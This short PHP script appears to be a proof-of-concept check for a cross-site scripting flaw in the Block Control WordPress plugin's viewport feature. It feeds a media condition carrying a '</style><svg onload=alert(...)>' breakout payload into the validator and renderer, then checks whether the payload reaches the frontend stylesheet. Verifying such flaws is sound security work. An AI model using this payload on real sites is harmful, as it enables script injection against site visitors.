<?php
// Verify block-control viewport media-condition breakout
use epiphyt\Block_Control\Viewport;

$payload = '(width<1px)</style><svg onload=alert(document.domain)>';
echo "is_valid_condition => " . var_export(Viewport::is_valid_condition($payload), true) . "\n";

$block = '<p class="x">hello</p>';
$out = Viewport::render($block, [ $payload ]);
echo "RENDER OUT: " . $out . "\n";

// Now compile what the frontend <style> would contain (block-supports store)
$css = wp_style_engine_get_stylesheet_from_context('block-supports', []);
echo "BLOCK-SUPPORTS CSS:\n" . $css . "\n";
echo "CONTAINS_BREAKOUT => " . (strpos($css, '</style><svg') !== false ? 'YES' : 'no') . "\n";
